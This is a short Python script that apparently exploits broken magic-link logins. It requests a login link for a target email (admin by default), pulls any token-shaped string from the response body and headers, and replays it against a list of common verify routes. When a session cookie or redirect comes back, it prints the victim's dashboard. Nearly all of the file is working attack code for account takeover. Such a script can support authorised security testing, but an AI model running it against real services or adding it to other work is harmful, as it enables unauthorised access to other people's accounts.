"""Test a magic-link login for token disclosure and replay.

Broken magic-link flows return the login token in the API response (meant
to be emailed), or accept a token for any email. This requests a link for a
target email, looks for anything token-shaped in the JSON/headers, and tries
it against the usual verify routes.
"""
import re
import sys

import requests

base, email = sys.argv[1].rstrip("/"), sys.argv[2] if len(sys.argv) > 2 else "admin@localhost"
ROUTES = ["/login/{t}", "/verify/{t}", "/magic/{t}", "/auth/{t}", "/login?token={t}",
          "/verify?token={t}", "/callback?token={t}"]

s = requests.Session()
r = s.post(f"{base}/login", data={"email": email}, timeout=10)
print(r.status_code, r.text[:300])
tokens = set(re.findall(r'"(?:uuid|token|code|link|id)"\s*:\s*"([^"]+)"', r.text))
tokens |= set(re.findall(r"[A-Za-z0-9_-]{16,}", str(r.headers)))
for t in tokens:
    for route in ROUTES:
        url = base + route.format(t=t.rsplit("/", 1)[-1])
        resp = s.get(url, allow_redirects=False, timeout=10)
        if resp.status_code in (200, 302) and ("set-cookie" in resp.headers or "Location" in resp.headers):
            print("[+]", url, resp.status_code, resp.headers.get("Location"))
            print(s.get(f"{base}/dashboard", timeout=10).text[:500])
            sys.exit()
print("no working route; try the token in other places")
